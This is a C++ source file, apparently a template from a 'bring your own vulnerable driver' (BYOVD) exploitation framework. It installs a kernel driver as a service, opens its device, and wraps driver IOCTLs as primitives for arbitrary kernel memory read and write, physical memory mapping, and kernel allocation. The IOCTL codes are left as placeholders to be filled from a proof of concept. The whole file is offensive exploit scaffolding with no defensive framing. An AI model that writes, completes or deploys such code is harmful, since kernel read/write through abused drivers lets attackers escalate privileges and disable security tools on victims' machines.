// template_adapter.cpp — Copy this file and replace DRIVER_NAME / IOCTL values.
// Rename to <sha8>_<family>.cpp and register in make_adapter().

#include "../primitive.hpp"
#include <windows.h>
#include <string>
#include <iostream>

// ----------------------------------------------------------------
// Replace these constants with the actual driver values from P6 PoC
// ----------------------------------------------------------------
#define DRIVER_DEVICE_NAME   L"\\\\.\\<DeviceName>"
#define IOCTL_READ_KERNEL    CTL_CODE(FILE_DEVICE_UNKNOWN, 0xXXX, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_WRITE_KERNEL   CTL_CODE(FILE_DEVICE_UNKNOWN, 0xXXX, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_ALLOC_KERNEL   CTL_CODE(FILE_DEVICE_UNKNOWN, 0xXXX, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_FREE_KERNEL    CTL_CODE(FILE_DEVICE_UNKNOWN, 0xXXX, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_MAP_PHYSICAL   CTL_CODE(FILE_DEVICE_UNKNOWN, 0xXXX, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_UNMAP_PHYSICAL CTL_CODE(FILE_DEVICE_UNKNOWN, 0xXXX, METHOD_BUFFERED, FILE_ANY_ACCESS)
// ----------------------------------------------------------------

namespace byovd {

class TemplateAdapter final : public IPrimitive {
public:
    ~TemplateAdapter() override { if (device_ != INVALID_HANDLE_VALUE) unload(); }

    bool load(const std::wstring& driver_path) override {
        // 1. Register service if not running
        SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
        if (!scm) { err_ = "OpenSCManager failed"; return false; }

        SC_HANDLE svc = OpenServiceW(scm, L"byovd_target", SERVICE_ALL_ACCESS);
        if (!svc) {
            svc = CreateServiceW(scm, L"byovd_target", L"byovd_target",
                SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
                SERVICE_ERROR_IGNORE, driver_path.c_str(),
                nullptr, nullptr, nullptr, nullptr, nullptr);
        }
        if (!svc) {
            err_ = "Create/OpenService failed (" + std::to_string(GetLastError()) + ")";
            CloseServiceHandle(scm);
            return false;
        }

        SERVICE_STATUS ss{};
        if (!StartServiceW(svc, 0, nullptr)) {
            if (GetLastError() != ERROR_SERVICE_ALREADY_RUNNING) {
                err_ = "StartService failed (" + std::to_string(GetLastError()) + ")";
                CloseServiceHandle(svc); CloseServiceHandle(scm);
                return false;
            }
        }
        CloseServiceHandle(svc); CloseServiceHandle(scm);

        // 2. Open device
        device_ = CreateFileW(DRIVER_DEVICE_NAME, GENERIC_READ | GENERIC_WRITE,
                               0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (device_ == INVALID_HANDLE_VALUE) {
            err_ = "CreateFile device failed (" + std::to_string(GetLastError()) + ")";
            return false;
        }
        return true;
    }

    void unload() override {
        if (device_ != INVALID_HANDLE_VALUE) {
            CloseHandle(device_);
            device_ = INVALID_HANDLE_VALUE;
        }
        SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
        if (!scm) return;
        SC_HANDLE svc = OpenServiceW(scm, L"byovd_target", SERVICE_ALL_ACCESS);
        if (svc) {
            SERVICE_STATUS ss{};
            ControlService(svc, SERVICE_CONTROL_STOP, &ss);
            DeleteService(svc);
            CloseServiceHandle(svc);
        }
        CloseServiceHandle(scm);
    }

    bool read_kernel(uint64_t kva, void* buf, size_t size) override {
        // Replace with driver-specific IOCTL buffer layout
        struct { uint64_t addr; uint32_t size; } req{ kva, static_cast<uint32_t>(size) };
        DWORD ret{};
        if (!DeviceIoControl(device_, IOCTL_READ_KERNEL,
                             &req, sizeof(req), buf, static_cast<DWORD>(size),
                             &ret, nullptr)) {
            err_ = "IOCTL_READ failed (" + std::to_string(GetLastError()) + ")";
            return false;
        }
        return ret == static_cast<DWORD>(size);
    }

    bool write_kernel(uint64_t kva, const void* buf, size_t size) override {
        struct WriteReq {
            uint64_t addr;
            uint32_t size;
            uint8_t  data[1];
        };
        std::vector<uint8_t> req(sizeof(uint64_t) + sizeof(uint32_t) + size);
        *reinterpret_cast<uint64_t*>(req.data())       = kva;
        *reinterpret_cast<uint32_t*>(req.data() + 8)  = static_cast<uint32_t>(size);
        std::memcpy(req.data() + 12, buf, size);
        DWORD ret{};
        if (!DeviceIoControl(device_, IOCTL_WRITE_KERNEL,
                             req.data(), static_cast<DWORD>(req.size()),
                             nullptr, 0, &ret, nullptr)) {
            err_ = "IOCTL_WRITE failed (" + std::to_string(GetLastError()) + ")";
            return false;
        }
        return true;
    }

    uint64_t map_physical(uint64_t phys_addr, size_t size) override {
        struct { uint64_t phys; uint64_t size; } req{ phys_addr, size };
        uint64_t mapped{};
        DWORD ret{};
        DeviceIoControl(device_, IOCTL_MAP_PHYSICAL, &req, sizeof(req),
                        &mapped, sizeof(mapped), &ret, nullptr);
        return mapped;
    }

    void unmap_physical(uint64_t user_va, size_t size) override {
        struct { uint64_t va; uint64_t size; } req{ user_va, size };
        DWORD ret{};
        DeviceIoControl(device_, IOCTL_UNMAP_PHYSICAL, &req, sizeof(req),
                        nullptr, 0, &ret, nullptr);
    }

    uint64_t alloc_kernel(size_t size, uint32_t tag = DEFAULT_TAG) override {
        struct { uint64_t size; uint32_t tag; } req{ size, tag };
        uint64_t kva{};
        DWORD ret{};
        DeviceIoControl(device_, IOCTL_ALLOC_KERNEL, &req, sizeof(req),
                        &kva, sizeof(kva), &ret, nullptr);
        return kva;
    }

    void free_kernel(uint64_t kva, uint32_t tag = DEFAULT_TAG) override {
        struct { uint64_t kva; uint32_t tag; } req{ kva, tag };
        DWORD ret{};
        DeviceIoControl(device_, IOCTL_FREE_KERNEL, &req, sizeof(req),
                        nullptr, 0, &ret, nullptr);
    }

    std::string last_error() const override { return err_; }

    Caps capabilities() const override {
        return { true, true, true, true, false };
    }

private:
    HANDLE      device_{ INVALID_HANDLE_VALUE };
    std::string err_;
};

} // namespace byovd
